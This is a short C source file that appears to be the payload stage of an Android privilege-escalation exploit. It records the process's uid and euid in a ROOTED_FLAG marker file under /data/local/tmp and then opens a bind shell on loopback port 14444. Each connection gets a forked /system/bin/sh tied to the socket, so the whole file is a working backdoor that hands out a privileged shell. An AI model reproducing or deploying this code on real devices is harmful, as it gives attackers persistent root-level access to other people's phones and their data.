#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>
static void write_marker(void){
 int fd=open("/data/local/tmp/uhidroot/ROOTED_FLAG",O_WRONLY|O_CREAT|O_TRUNC,0666);
 if(fd>=0){char b[512];int n=snprintf(b,sizeof(b),"uid=%d euid=%d\n",getuid(),geteuid());write(fd,b,n);close(fd);chmod("/data/local/tmp/uhidroot/ROOTED_FLAG",0666);} }
int main(int argc,char**argv){
 write_marker();
 int serve=(argc>1 && !strcmp(argv[1],"--serve"));
 if(!serve){
   int fd=open("/data/local/tmp/uhidroot/ROOTED_FLAG",O_WRONLY|O_APPEND); if(fd>=0){char b[64];int n=snprintf(b,sizeof(b),"payload pid=%d\n",getpid());write(fd,b,n);close(fd);} }
 int l=socket(AF_INET,SOCK_STREAM,0); int one=1; setsockopt(l,SOL_SOCKET,SO_REUSEADDR,&one,sizeof(one));
 struct sockaddr_in a={.sin_family=AF_INET,.sin_addr.s_addr=htonl(INADDR_LOOPBACK),.sin_port=htons(14444)};
 if(bind(l,(void*)&a,sizeof(a))==0 && listen(l,8)==0){
   int fd=open("/data/local/tmp/uhidroot/ROOTED_FLAG",O_WRONLY|O_APPEND); if(fd>=0){char b[64];int n=snprintf(b,sizeof(b),"listen=ok pid=%d\n",getpid());write(fd,b,n);close(fd);}
   for(;;){int c=accept(l,NULL,NULL); if(c<0){if(errno==EINTR)continue;break;}
     pid_t p=fork(); if(p==0){dup2(c,0);dup2(c,1);dup2(c,2);close(c);execl("/system/bin/sh","sh",NULL);_exit(127);} close(c);
   }
 }
 sleep(3600); return 0;
}
